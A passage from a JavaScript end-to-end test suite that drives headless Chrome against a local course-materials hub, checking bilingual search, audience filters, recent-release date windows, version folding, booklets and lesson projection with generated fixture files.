    assert.equal(weekendShown[6], addCivilDays(nextMon, 6));

    // === Check P1 #2 (Step 2 native Recent & Search on "/", plus Step 3 Ops handoff & /classic direct query support) ===
    // 2a: Click "最近发布" -> renders natively on "/" with .recent-bar and Recent nav active.
    await chrome.client.evaluate(`(() => {
      document.querySelectorAll('#hub-primary-nav button')[1]?.click();
    })()`);
    const recentNative = await waitUntil(`(() => {
      const nav = document.querySelectorAll('#hub-primary-nav button')[1];
      const bar = document.querySelector('.recent-bar');
      return (location.pathname === '/' && nav && nav.classList.contains('on') && bar)
        ? { pathname: location.pathname, buckets: document.querySelectorAll('.date-bucket').length }
        : null;
    })()`);
    assert.equal(recentNative.pathname, '/');
    assert.ok(recentNative.buckets >= 1);

    // 2b: From "/", click "准备 & QA" -> renders natively on "/" with .ops-head-bar & Ops nav active (Step 3).
    await chrome.client.evaluate(`(() => {
      document.querySelectorAll('#hub-primary-nav button')[3]?.click();
    })()`);
    const opsLanding = await waitUntil(`(() => {
      const nav = document.querySelectorAll('#hub-primary-nav button')[3];
      const bar = document.querySelector('.ops-head-bar');
      return (location.pathname === '/' && nav && nav.classList.contains('on') && bar)
        ? { pathname: location.pathname, hasQa: Boolean(document.querySelector('.qa-report')) }
        : null;
    })()`);
    assert.equal(opsLanding.pathname, '/');
    assert.equal(opsLanding.hasQa, true);

    // 2b-retired: /classic returns 404 after Step 5 retirement, while /recent, /materials, and /?q=Limits render natively in index.html.
    const retiredResp = await fetch(`${baseUrl}/classic`);
    assert.equal(retiredResp.status, 404, '/classic must return 404 after Step 5 retirement');
    await navigateAndWait(chrome.client, `${baseUrl}/recent`);
    const deepRecent = await waitUntil(`Boolean(document.querySelector('.recent-bar')) && document.querySelectorAll('#hub-primary-nav button')[1]?.classList.contains('on')`);
    assert.equal(deepRecent, true);
    await navigateAndWait(chrome.client, `${baseUrl}/materials`);
    const deepLib = await waitUntil(`Boolean(document.querySelector('#view .lib-bar') && document.querySelector('#view table.res'))`);
    assert.equal(deepLib, true);
    await navigateAndWait(chrome.client, `${baseUrl}/?q=Limits`);
    const deepSearch = await waitUntil(`(() => {
      const inp = document.getElementById('q');
      const groups = Array.from(document.querySelectorAll('#view .search-group'));
      if (!inp || groups.length === 0) return null;
      return {
        queryVal: inp.value,
        groupCount: groups.length,
        allText: groups.map(g => g.textContent || '').join(' | ')
      };
    })()`);
    assert.equal(deepSearch.queryVal, 'Limits');
    assert.ok(deepSearch.groupCount >= 1);
    assert.ok(deepSearch.allText.includes('CALC1-L01_Limits_Student.pdf'));

    // 2d: From "/", type "Limits" and press Enter -> renders native live Search view right on "/"!
    await navigateAndWait(chrome.client, `${baseUrl}/`);
    await waitUntil(`Boolean(document.getElementById('q')) && document.querySelectorAll('#view .grp').length > 0`);
    await chrome.client.evaluate(`(() => {
      const inp = document.getElementById('q');
      inp.value = 'Limits';
      inp.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
    })()`);
    const nativeSearch = await waitUntil(`(() => {
      const groups = Array.from(document.querySelectorAll('#view .search-group'));
      if (location.pathname !== '/' || groups.length === 0) return null;
      return {
        pathname: location.pathname,
        queryVal: document.getElementById('q')?.value || '',
        groupCount: groups.length,
        allText: groups.map(g => g.textContent || '').join(' | ')
      };
    })()`);
    assert.equal(nativeSearch.pathname, '/');
    assert.equal(nativeSearch.queryVal, 'Limits');
    assert.ok(nativeSearch.groupCount >= 1);
    assert.ok(nativeSearch.allText.includes('CALC1-L01_Limits_Student.pdf'));

    // === Check P1 #1 (Slot projection from real homepage "/") ===
    // 1a: Click PHYS1-L01 (second course, NOT default CALC1-L01) -> /projection selects PHYS1-L01 & mounts Kinematics deck!
    await navigateAndWait(chrome.client, `${baseUrl}/`);
    await waitUntil(`Boolean(document.querySelector('.grp[data-lesson-id="PHYS1-L01"] .proj-btn'))`);
    await chrome.client.evaluate(`(() => {
      document.querySelector('.grp[data-lesson-id="PHYS1-L01"] .proj-btn')?.click();
    })()`);
    const physProj = await waitUntil(`(() => {
      if (!location.pathname.endsWith('/projection')) return null;
      const active = document.querySelector('.lesson-item.active');
      const frame = document.getElementById('stage-frame');
      if (!active || !frame || !frame.getAttribute('src')) return null;
      return {
        href: location.href,
        courseId: active.dataset.courseId,
        lessonId: active.dataset.lessonId,
        title: document.getElementById('active-lesson-title')?.textContent || '',
        stageSrc: frame.getAttribute('src')
      };
    })()`);
    assert.ok(physProj.href.includes('course_id=PHYS1') && physProj.href.includes('lesson_id=PHYS1-L01'));
    assert.equal(physProj.courseId, 'PHYS1');
    assert.equal(physProj.lessonId, 'PHYS1-L01');
    assert.ok(physProj.title.includes('Kinematics'));
    const physDeckResp = await fetch(physProj.stageSrc);
    assert.equal(physDeckResp.status, 200);
    assert.ok((await physDeckResp.text()).includes('Physics Kinematics Deck'));

    // 1b: Unavailable target (CALC1-L02 has no deck; CALC1-L01 is available pointer) -> stay in selection state, do NOT show CALC1-L01!
    await navigateAndWait(chrome.client, `${baseUrl}/`);
    await waitUntil(`Boolean(document.querySelector('.grp[data-lesson-id="CALC1-L02"] .proj-btn'))`);
    await chrome.client.evaluate(`(() => {
      document.querySelector('.grp[data-lesson-id="CALC1-L02"] .proj-btn')?.click();
    })()`);
    await waitUntil(`location.pathname.endsWith('/projection') && document.querySelectorAll('.lesson-item').length >= 4`);
    await sleep(300);
    const noDeckState = await chrome.client.evaluate(`({
      href: location.href,
      activeCount: document.querySelectorAll('.lesson-item.active').length,
      hasFrame: Boolean(document.getElementById('stage-frame')),
      emptyText: document.getElementById('empty-stage')?.textContent || ''
    })`);
    assert.ok(noDeckState.href.includes('course_id=CALC1') && noDeckState.href.includes('lesson_id=CALC1-L02'));
    assert.equal(noDeckState.activeCount, 0, 'Unavailable slot target must not fall back to another lesson');
    assert.equal(noDeckState.hasFrame, false, 'Unavailable slot target must not mount another lesson deck');
    assert.ok(noDeckState.emptyText.includes('CALC1-L02'));

    // 1c: Non-existent target -> also stays in selection state, never shows CALC1-L01.
    await navigateAndWait(chrome.client, `${baseUrl}/projection?course_id=PHYS1&lesson_id=NON_EXISTENT`);
    await waitUntil(`document.querySelectorAll('.lesson-item').length >= 4`);
    await sleep(300);
    const missingState = await chrome.client.evaluate(`({
      activeCount: document.querySelectorAll('.lesson-item.active').length,
      hasFrame: Boolean(document.getElementById('stage-frame')),
      emptyText: document.getElementById('empty-stage')?.textContent || ''
    })`);
    assert.equal(missingState.activeCount, 0);
    assert.equal(missingState.hasFrame, false);
    assert.ok(missingState.emptyText.includes('NON_EXISTENT'));

    assert.deepEqual(pageErrors, [], `Expected 0 console/page errors in R2 UI E2E, got: ${pageErrors.join('; ')}`);
  });
});

test('Real Chrome E2E (Step 2): bilingual search + conservative filters, recent windows/custom range/0374fc1 collapse, booklets, and library on "/"', async () => {
  await withCleanup(async (register) => {
    const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-step2-ui-ws-'));
    logResource({ kind: 'tmpdir', path: wsDir });
    register(() => fs.rmSync(wsDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }));

    const nowSec = Math.floor(Date.now() / 1000);
    const pad2 = (n) => String(n).padStart(2, '0');
    const localIsoFromSec = (sec) => {
      const d = new Date(sec * 1000);
      return `${d.getFullYear()}-${pad2(d.getMonth() + 1)}-${pad2(d.getDate())}`;
    };
    const day2Sec = nowSec - 2 * 86400;
    const day8Sec = nowSec - 8 * 86400;
    const day10Sec = nowSec - 10 * 86400;
    const day12Sec = nowSec - 12 * 86400;
    const day20Sec = nowSec - 20 * 86400;
    const day55Sec = nowSec - 55 * 86400;
    const day8Iso = localIsoFromSec(day8Sec);
    const day10Iso = localIsoFromSec(day10Sec);
    const day12Iso = localIsoFromSec(day12Sec);
    const day55Iso = localIsoFromSec(day55Sec);
    const day57Iso = localIsoFromSec(day55Sec - 2 * 86400);
    const day53Iso = localIsoFromSec(day55Sec + 2 * 86400);
    const todayIso = localIsoFromSec(nowSec);

    fs.mkdirSync(path.join(wsDir, 'schedules'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'worksheets', 'u1'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'worksheets', 'u2'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'notes'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'booklets'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Physics_I', 'notes'), { recursive: true });

    const minimalPdf = (label) => Buffer.from(
      `%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n` +
      `2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n` +
      `3 0 obj << /Type /Page /Parent 2 0 R /Contents 4 0 R >> endobj\n` +
      `4 0 obj << /Length ${label.length + 12} >> stream\nBT (${label}) Tj ET\nendstream endobj\n%%EOF\n`,
      'utf8'
    );
    const writeTimed = (rel, content, mtimeSec) => {
      const p = path.join(wsDir, rel);
      fs.writeFileSync(p, content);
      fs.utimesSync(p, mtimeSec, mtimeSec);
    };

    fs.writeFileSync(
      path.join(wsDir, 'schedules', 'calc1.csv'),
      `lesson_id,date,period,start_time,end_time,title,kind,topics,notes\nCALC1-L01,${todayIso},P1,08:30,09:20,Limits and Continuity,lesson,1.1,Intro\n`,
      'utf8'
    );
    fs.writeFileSync(
      path.join(wsDir, 'schedules', 'phys1.json'),
      JSON.stringify({
        lessons: [{
          lesson_id: 'PHYS1-L01',
          date: todayIso,
          period: 'P2',
          start_time: '10:00',
          end_time: '10:50',
          title: 'Kinematics Graphs',
          kind: 'lesson',
          topics: ['1.1'],
          notes: 'Motion'
        }]
      }, null, 2) + '\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(wsDir, 'teachinghub.json'),
      JSON.stringify({
        schema_version: 'teachinghub-config-1',
        workspace_name: 'Step 2 UI Verification Workspace',
        locale: 'zh-CN',
        server: { host: '127.0.0.1', port: 0 },
        courses: [
          {
            id: 'CALC1',
            name: 'Calculus I',
            short: 'Calc I',
            color: '#2C5D82',
            root: 'courses/Calculus_I',
            schedule: { format: 'csv', path: 'schedules/calc1.csv' },
            topics: { '1.1': 'Limits', '2.1': 'Derivatives' }
          },
          {
            id: 'PHYS1',
            name: 'Physics I',
            short: 'Phys I',
            color: '#2E6F56',
            root: 'courses/Physics_I',
            schedule: { format: 'json', path: 'schedules/phys1.json' },
            topics: { '1.1': 'Kinematics' }
          }
        ],
        calendar: { hide_ordinary_weekends: true }
      }, null, 2) + '\n',
      'utf8'
    );

    // Search & audience test files (2 days ago).
    writeTimed('courses/Calculus_I/worksheets/u1/CALC1-L01_Limits_Student.pdf', minimalPdf('Limits student sheet'), day2Sec);
    writeTimed('courses/Calculus_I/worksheets/u1/CALC1-L01_Limits_Teacher_Key.pdf', minimalPdf('Limits teacher answer key'), day2Sec);
    writeTimed('courses/Calculus_I/worksheets/u1/U1_Limits_Unlabeled_Practice.pdf', minimalPdf('Limits unlabeled sheet'), day2Sec);

    // Same material published as v1, v2, v3 on three distinct days (12d, 10d, 8d ago)
    // for filter-before-collapse R2 acceptance verification!
    writeTimed('courses/Calculus_I/notes/U1_Series_Guide_Student_v1.pdf', minimalPdf('Series guide v1'), day12Sec);
    writeTimed('courses/Calculus_I/notes/U1_Series_Guide_Student_v2.pdf', minimalPdf('Series guide v2'), day10Sec);
    writeTimed('courses/Calculus_I/notes/U1_Series_Guide_Student_v3.pdf', minimalPdf('Series guide v3'), day8Sec);

    // Cross-unit same-stem files (20 days ago -> outside 14d, inside 30d; MUST NOT collapse per 0374fc1).
    writeTimed('courses/Calculus_I/worksheets/u1/Review_Practice_Student.pdf', minimalPdf('Unit 1 review'), day20Sec);
    writeTimed('courses/Calculus_I/worksheets/u2/Review_Practice_Student.pdf', minimalPdf('Unit 2 review'), day20Sec);

    // Older file (55 days ago -> outside 30d, inside 90d & custom range).
    writeTimed('courses/Calculus_I/worksheets/u1/Historical_Derivatives_Student.pdf', minimalPdf('Old derivatives practice'), day55Sec);

    // Booklets: CALC1 WS booklet (v1 + v2 student, teacher, unknown) + PHYS1 notes booklet (v1 + v2 student).
    writeTimed('courses/Calculus_I/booklets/CALC1_Unit1_WS_Booklet_Student_v1.pdf', minimalPdf('Unit 1 WS Booklet v1'), day20Sec);
    writeTimed('courses/Calculus_I/booklets/CALC1_Unit1_WS_Booklet_Student_v2.pdf', minimalPdf('Unit 1 WS Booklet v2'), day2Sec);
    writeTimed('courses/Calculus_I/booklets/CALC1_Unit1_WS_Booklet_Teacher_v1.pdf', minimalPdf('Unit 1 WS Booklet teacher'), day2Sec);
    writeTimed('courses/Calculus_I/booklets/CALC1_Unit1_WS_Booklet_Unlabeled.pdf', minimalPdf('Unit 1 WS Booklet unlabeled'), day2Sec);
    writeTimed('courses/Physics_I/notes/PHYS1-L01_Kinematics_Booklet_Student_v1.md', '# Kinematics Booklet v1\n', day20Sec);
    writeTimed('courses/Physics_I/notes/PHYS1-L01_Kinematics_Booklet_Student_v2.md', '# Kinematics Booklet v2\n', day2Sec);

    const hub = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
    register(() => hub.stop());
    const chrome = await launchChrome();
    register(() => chrome.stop());
    const pageErrors = [];
    chrome.client.on('Runtime.exceptionThrown', (p) => pageErrors.push(JSON.stringify(p)));
    chrome.client.on('Log.entryAdded', (p) => {
      if (p.entry && p.entry.level === 'error') pageErrors.push(JSON.stringify(p.entry));
    });

    const baseUrl = `http://127.0.0.1:${hub.hubPort}`;
    const waitUntil = async (expr, timeoutMs = 6000) => {
      const deadline = Date.now() + timeoutMs;
      let last;
      while (Date.now() < deadline) {
        try {
          last = await chrome.client.evaluate(expr);
          if (last) return last;
        } catch (_) {}
        await sleep(100);
      }
      throw new Error(`Timed out waiting for condition: ${expr} (last=${JSON.stringify(last)})`);
    };

    await navigateAndWait(chrome.client, `${baseUrl}/`);
    await waitUntil(`document.querySelectorAll('#view .grp').length >= 1`);

    // 1. Bilingual live search + IME compositionend + Filter popover conservative audience.
    await chrome.client.evaluate(`(() => {
      const inp = document.getElementById('q');
      inp.value = '极限';
      inp.dispatchEvent(new Event('compositionend', { bubbles: true }));
    })()`);
    const searchAll = await waitUntil(`(() => {
      const gs = Array.from(document.querySelectorAll('#view .search-group'));
      if (location.pathname !== '/' || gs.length === 0) return null;
      return { count: gs.length, html: document.getElementById('view').innerHTML };
    })()`);
    assert.ok(searchAll.count >= 1);
    assert.ok(searchAll.html.includes('CALC1-L01_Limits_Student.pdf'));
    assert.ok(searchAll.html.includes('U1_Limits_Unlabeled_Practice.pdf'));

    // Filter to Student audience via Filter popover: unknown & teacher MUST be excluded!
    await chrome.client.evaluate(`(() => {
      document.getElementById('filter-trigger')?.click();
      document.querySelector('[data-filter-aud="student"]')?.click();
    })()`);
    const searchStudent = await waitUntil(`(() => {
      const strip = document.querySelector('.active-filter-strip')?.textContent || '';
      if (!strip.includes('学生版')) return null;
      return { html: document.getElementById('view').innerHTML, strip };
    })()`);
    assert.ok(searchStudent.html.includes('CALC1-L01_Limits_Student.pdf'));
    assert.equal(searchStudent.html.includes('U1_Limits_Unlabeled_Practice.pdf'), false, 'unknown audience MUST be excluded from student filter');
    assert.equal(searchStudent.html.includes('CALC1-L01_Limits_Teacher_Key.pdf'), false, 'teacher audience MUST be excluded from student filter');

    // Switch filter to Unknown audience: unlabeled file MUST show up with unknown tag.
    await chrome.client.evaluate(`(() => {
      document.querySelector('[data-filter-aud="unknown"]')?.click();
    })()`);
    const searchUnknown = await waitUntil(`(() => {
      const strip = document.querySelector('.active-filter-strip')?.textContent || '';
      if (!strip.includes('未知受众')) return null;
      return { html: document.getElementById('view').innerHTML };
    })()`);
    assert.ok(searchUnknown.html.includes('U1_Limits_Unlabeled_Practice.pdf'));
    assert.equal(searchUnknown.html.includes('CALC1-L01_Limits_Student.pdf'), false);

    // Clear filters and search.
    await chrome.client.evaluate(`(() => {
      document.querySelector('.active-filter-strip button')?.click();
      document.getElementById('q-clear')?.click();
    })()`);
    await waitUntil(`document.querySelectorAll('#view .wk').length >= 1`);

    // 2. Native Recent Releases: 14d / 30d (0374fc1 cross-unit distinct + v1/v2 collapse) / 90d / custom range / category pills.
    await chrome.client.evaluate(`(() => {
      document.querySelectorAll('#hub-primary-nav button')[1]?.click();
    })()`);
    await waitUntil(`Boolean(document.querySelector('.recent-bar')) && !document.querySelector('[data-recent-loading]')`);

    // 14d window excludes 20d and 55d files.
    await chrome.client.evaluate(`(() => {
      document.querySelector('[data-recent-days="14"]')?.click();
    })()`);
    const recent14 = await waitUntil(`(() => {
      const onBtn = document.querySelector('[data-recent-days="14"].on');
      if (!onBtn || document.querySelector('[data-recent-loading]')) return null;
      return { html: document.getElementById('view').innerHTML };
    })()`);
    assert.ok(recent14.html.includes('CALC1-L01_Limits_Student.pdf'));
    assert.equal(recent14.html.includes('Review_Practice_Student.pdf'), false);
    assert.equal(recent14.html.includes('Historical_Derivatives_Student.pdf'), false);

    // 30d window keeps U1 & U2 Review_Practice_Student.pdf as TWO distinct groups (0374fc1) and folds PHYS1 v1 into v2.
    await chrome.client.evaluate(`(() => {
      document.querySelector('[data-recent-days="30"]')?.click();
    })()`);
    const recent30 = await waitUntil(`(() => {
      const onBtn = document.querySelector('[data-recent-days="30"].on');
      if (!onBtn || document.querySelector('[data-recent-loading]')) return null;
      const cards = Array.from(document.querySelectorAll('#view .search-group'));
      const reviewCards = cards.filter(c => (c.textContent || '').includes('Review_Practice_Student.pdf'));
      return {
        html: document.getElementById('view').innerHTML,
        reviewCount: reviewCards.length,
        reviewKeys: reviewCards.map(c => c.dataset.groupKey)
      };
    })()`);
    assert.equal(recent30.reviewCount, 2, `0374fc1 cross-unit files must stay 2 distinct groups, got ${recent30.reviewKeys}`);
    assert.ok(recent30.html.includes('PHYS1-L01_Kinematics_Booklet_Student_v2.md'));
    assert.ok(recent30.html.includes('+1 旧版'));
    assert.equal(recent30.html.includes('Historical_Derivatives_Student.pdf'), false);

    // 90d window includes the 55-day-old file.
    await chrome.client.evaluate(`(() => {
      document.querySelector('[data-recent-days="90"]')?.click();
    })()`);
    const recent90 = await waitUntil(`(() => {
      const onBtn = document.querySelector('[data-recent-days="90"].on');
      if (!onBtn || document.querySelector('[data-recent-loading]')) return null;
      const html = document.getElementById('view').innerHTML;
      return html.includes('Historical_Derivatives_Student.pdf') ? { ok: true } : null;
    })()`);
    assert.equal(recent90.ok, true);

    // Custom date range: reject invalid order, then accept inclusive range isolating the 55-day-old file.
    await chrome.client.evaluate(`(() => {
      document.querySelector('[data-recent-custom="1"]')?.click();
    })()`);
    await waitUntil(`Boolean(document.getElementById('recent-start'))`);
    await chrome.client.evaluate(`(() => {
      document.getElementById('recent-start').value = ${JSON.stringify(day53Iso)};
      document.getElementById('recent-end').value = ${JSON.stringify(day57Iso)};
      document.querySelector('.recent-bar button[type="submit"]')?.click();
    })()`);
    const rangeErr = await waitUntil(`document.getElementById('recent-error')?.textContent?.trim() || ''`);
    assert.ok(rangeErr.length > 0, 'Inverted custom date range must show validation error');

    await chrome.client.evaluate(`(() => {
      document.getElementById('recent-start').value = ${JSON.stringify(day57Iso)};
      document.getElementById('recent-end').value = ${JSON.stringify(day53Iso)};
      document.querySelector('.recent-bar button[type="submit"]')?.click();
    })()`);
    const rangeHit = await waitUntil(`(() => {
      if (document.querySelector('[data-recent-loading]')) return null;
      const html = document.getElementById('view').innerHTML;
      if (!html.includes(${JSON.stringify(day55Iso)}) || !html.includes('Historical_Derivatives_Student.pdf')) return null;
      return { html };
    })()`);
    assert.equal(rangeHit.html.includes('CALC1-L01_Limits_Student.pdf'), false, '2-day-old file must be outside custom 55d range');

    // Step 2 R2 P1 acceptance: v1 (day12), v2 (day10), v3 (day8) filter-before-collapse!
    // (a) Query ONLY v2's day -> shows ONLY v2, count=1 file, no v1/v3, no history fold.
    await chrome.client.evaluate(`(() => {
      document.getElementById('recent-start').value = ${JSON.stringify(day10Iso)};
      document.getElementById('recent-end').value = ${JSON.stringify(day10Iso)};
      document.querySelector('.recent-bar button[type="submit"]')?.click();
    })()`);
    const onlyV2Dom = await waitUntil(`(() => {
      const cnt = document.querySelector('.recent-right .count')?.textContent || '';
      if (!cnt.includes(${JSON.stringify(day10Iso)} + ' 至 ' + ${JSON.stringify(day10Iso)})) return null;
      return {
        summary: cnt,
        html: document.getElementById('view').innerHTML,
        groups: document.querySelectorAll('#view .search-group').length,
        folds: document.querySelectorAll('#view .search-group details.fold').length
      };
    })()`);
    assert.equal(onlyV2Dom.groups, 1);
    assert.equal(onlyV2Dom.folds, 0, 'Single-day v2 query must not expose out-of-range history');
    assert.ok(onlyV2Dom.summary.includes('1 组资料 · 1 份文件'), `Expected 1 group / 1 file, got: ${onlyV2Dom.summary}`);
    assert.ok(onlyV2Dom.html.includes('U1_Series_Guide_Student_v2.pdf'));
    assert.equal(onlyV2Dom.html.includes('U1_Series_Guide_Student_v1.pdf'), false);
    assert.equal(onlyV2Dom.html.includes('U1_Series_Guide_Student_v3.pdf'), false);

    // (b) Query first two days [day12, day10] -> shows v2 + history v1 (2 files), excludes v3!
    await chrome.client.evaluate(`(() => {
      document.getElementById('recent-start').value = ${JSON.stringify(day12Iso)};
      document.getElementById('recent-end').value = ${JSON.stringify(day10Iso)};
      document.querySelector('.recent-bar button[type="submit"]')?.click();
    })()`);
    const twoDaysDom = await waitUntil(`(() => {
      const cnt = document.querySelector('.recent-right .count')?.textContent || '';
      if (!cnt.includes(${JSON.stringify(day12Iso)} + ' 至 ' + ${JSON.stringify(day10Iso)})) return null;
      return {
        summary: cnt,
        html: document.getElementById('view').innerHTML,
        groups: document.querySelectorAll('#view .search-group').length,
        folds: document.querySelectorAll('#view .search-group details.fold').length
      };
    })()`);
    assert.equal(twoDaysDom.groups, 1);
    assert.equal(twoDaysDom.folds, 1);
    assert.ok(twoDaysDom.summary.includes('1 组资料 · 2 份文件'), `Expected 1 group / 2 files, got: ${twoDaysDom.summary}`);
    assert.ok(twoDaysDom.html.includes('U1_Series_Guide_Student_v2.pdf'));
    assert.ok(twoDaysDom.html.includes('U1_Series_Guide_Student_v1.pdf'));
    assert.ok(twoDaysDom.html.includes('+1 旧版'));
    assert.equal(twoDaysDom.html.includes('U1_Series_Guide_Student_v3.pdf'), false);

    // (c) Query all three days [day12, day8] -> collapses v3 + [v2, v1] into 1 group (3 files)!
    await chrome.client.evaluate(`(() => {
      document.getElementById('recent-start').value = ${JSON.stringify(day12Iso)};
      document.getElementById('recent-end').value = ${JSON.stringify(day8Iso)};
      document.querySelector('.recent-bar button[type="submit"]')?.click();
    })()`);
    const threeDaysDom = await waitUntil(`(() => {
      const cnt = document.querySelector('.recent-right .count')?.textContent || '';
      if (!cnt.includes(${JSON.stringify(day12Iso)} + ' 至 ' + ${JSON.stringify(day8Iso)})) return null;
      return {
        summary: cnt,
        html: document.getElementById('view').innerHTML,
        groups: document.querySelectorAll('#view .search-group').length
      };
    })()`);
    assert.equal(threeDaysDom.groups, 1);
    assert.ok(threeDaysDom.summary.includes('1 组资料 · 3 份文件'), `Expected 1 group / 3 files, got: ${threeDaysDom.summary}`);
    assert.ok(threeDaysDom.html.includes('U1_Series_Guide_Student_v3.pdf'));
    assert.ok(threeDaysDom.html.includes('U1_Series_Guide_Student_v2.pdf'));
    assert.ok(threeDaysDom.html.includes('U1_Series_Guide_Student_v1.pdf'));
    assert.ok(threeDaysDom.html.includes('+2 旧版'));

    // (d) Query ONLY v3's day [day8, day8] -> shows ONLY v3, count=1 file, no out-of-range v1/v2!
    await chrome.client.evaluate(`(() => {
      document.getElementById('recent-start').value = ${JSON.stringify(day8Iso)};
      document.getElementById('recent-end').value = ${JSON.stringify(day8Iso)};
      document.querySelector('.recent-bar button[type="submit"]')?.click();
    })()`);
    const onlyV3Dom = await waitUntil(`(() => {
      const cnt = document.querySelector('.recent-right .count')?.textContent || '';
      if (!cnt.includes(${JSON.stringify(day8Iso)} + ' 至 ' + ${JSON.stringify(day8Iso)})) return null;
      return {
        summary: cnt,
        html: document.getElementById('view').innerHTML,
        groups: document.querySelectorAll('#view .search-group').length,
        folds: document.querySelectorAll('#view .search-group details.fold').length
      };
    })()`);
    assert.equal(onlyV3Dom.groups, 1);
    assert.equal(onlyV3Dom.folds, 0, 'Single-day v3 query must not expose out-of-range v1/v2 history');
    assert.ok(onlyV3Dom.summary.includes('1 组资料 · 1 份文件'), `Expected 1 group / 1 file, got: ${onlyV3Dom.summary}`);
    assert.ok(onlyV3Dom.html.includes('U1_Series_Guide_Student_v3.pdf'));
    assert.equal(onlyV3Dom.html.includes('U1_Series_Guide_Student_v2.pdf'), false);
    assert.equal(onlyV3Dom.html.includes('U1_Series_Guide_Student_v1.pdf'), false);

    // Category pill filter & Reset 30d.
    await chrome.client.evaluate(`(() => {
      document.querySelector('.recent-custom button[type="button"]')?.click();
    })()`);
    await waitUntil(`Boolean(document.querySelector('[data-recent-days="30"].on')) && !document.querySelector('[data-recent-loading]')`);
    await chrome.client.evaluate(`(() => {
      document.querySelector('[data-recent-cat="review"]')?.click();
    })()`);
    const catReview = await waitUntil(`(() => {
      if (!document.querySelector('[data-recent-cat="review"].on')) return null;
      return { html: document.getElementById('view').innerHTML };
    })()`);
    assert.ok(catReview.html.includes('Review_Practice_Student.pdf'));

    // 3. Native WS/HW Booklets: dynamic CALC1 + PHYS1, student column isolation, v1/v2 folding.
    await chrome.client.evaluate(`(() => {
      document.querySelectorAll('#hub-primary-nav button')[2]?.click();
    })()`);
    const bookState = await waitUntil(`(() => {
      const secs = Array.from(document.querySelectorAll('[data-booklet-course]'));
      if (secs.length < 2) return null;
      const stuCells = Array.from(document.querySelectorAll('.bk-col-stu')).map(el => el.textContent || '').join(' | ');
      const teaCells = Array.from(document.querySelectorAll('.bk-col-tea')).map(el => el.textContent || '').join(' | ');
      const folds = Array.from(document.querySelectorAll('#view details.fold')).map(el => el.textContent || '').join(' | ');
      return {
        courses: secs.map(s => s.dataset.bookletCourse),
        stuCells,
        teaCells,
        folds
      };
    })()`);
    assert.deepEqual(bookState.courses, ['CALC1', 'PHYS1']);
    assert.ok(bookState.stuCells.includes('CALC1_Unit1_WS_Booklet_Student_v2.pdf'));
    assert.ok(bookState.stuCells.includes('PHYS1-L01_Kinematics_Booklet_Student_v2.md'));
    assert.equal(bookState.stuCells.includes('CALC1_Unit1_WS_Booklet_Unlabeled.pdf'), false, 'unknown booklet MUST NOT appear in student column');
    assert.ok(bookState.teaCells.includes('CALC1_Unit1_WS_Booklet_Unlabeled.pdf'));
    assert.ok(bookState.teaCells.includes('CALC1_Unit1_WS_Booklet_Teacher_v1.pdf'));
    assert.ok(bookState.folds.includes('CALC1_Unit1_WS_Booklet_Student_v1.pdf'));
    assert.ok(bookState.folds.includes('PHYS1-L01_Kinematics_Booklet_Student_v1.md'));

    // 4. Native Library & Pacing + EN toggle without errors.
    await chrome.client.evaluate(`(() => {
      document.querySelector('#bar button[aria-label="更多功能"]')?.click();
      document.querySelectorAll('.popover .pop-item')[1]?.click();
    })()`);
    const libState = await waitUntil(`(() => {
      const rows = document.querySelectorAll('#view table.res tr').length;
      return (location.pathname === '/' && rows >= 5) ? { rows } : null;
    })()`);
    assert.ok(libState.rows >= 5);

    await chrome.client.evaluate(`(() => {
      document.getElementById('lang-toggle')?.click();
    })()`);
    const enTitle = await waitUntil(`(() => {
      const h2 = document.querySelector('#view .libhead h2')?.textContent || '';
      return h2 === 'All Materials' ? h2 : null;
    })()`);
    assert.equal(enTitle, 'All Materials');

    assert.deepEqual(pageErrors, [], `Expected 0 console/page errors in Step 2 UI E2E, got: ${pageErrors.join('; ')}`);
  });
});

test('Real Chrome E2E (Step 3): native Ops/QA, print reset confirm, #fbmodal/#gfmodal/#feedbackaction, eae592c drift isolation, and #file-inspector', async () => {
  await withCleanup(async (register) => {
    const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-step3-e2e-'));
    register(() => fs.rmSync(wsDir, { recursive: true, force: true }));

    const now = new Date();
    const pad2 = (n) => String(n).padStart(2, '0');
    const localTodayIso = `${now.getFullYear()}-${pad2(now.getMonth() + 1)}-${pad2(now.getDate())}`;
    const addCivilDays = (iso, delta) => {
      const d = new Date(`${iso}T12:00:00Z`);
      d.setUTCDate(d.getUTCDate() + delta);
      return d.toISOString().slice(0, 10);
    };
    const quizDate = addCivilDays(localTodayIso, 2);
    const lessonDate = addCivilDays(localTodayIso, 1);

    fs.mkdirSync(path.join(wsDir, 'schedules'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'worksheets'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'quizzes'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Physics_I', 'notes'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, '.teachinghub'), { recursive: true });

    const writeSchedule = (quizTitle) => {
      fs.writeFileSync(
        path.join(wsDir, 'schedules', 'calc1.csv'),
        'lesson_id,date,period,start_time,end_time,title,kind,topics,notes\n' +
          `CALC1-L01,${lessonDate},P1,08:30,09:20,Limits Overview,lesson,1.1,Core lesson\n` +
          `,${quizDate},P1,08:30,09:20,${quizTitle},quiz,1.1,20-min quiz\n`,
        'utf8'
      );
    };
    writeSchedule('Unit 1 Limits Quiz');

    fs.writeFileSync(
      path.join(wsDir, 'schedules', 'phys1.json'),
      JSON.stringify({
        lessons: [
          {
            lesson_id: 'PHYS1-L01',
            date: lessonDate,
            period: 'P2',
            title: 'Kinematics Intro',
            kind: 'lesson',
            topics: ['1.1']
          }
        ]
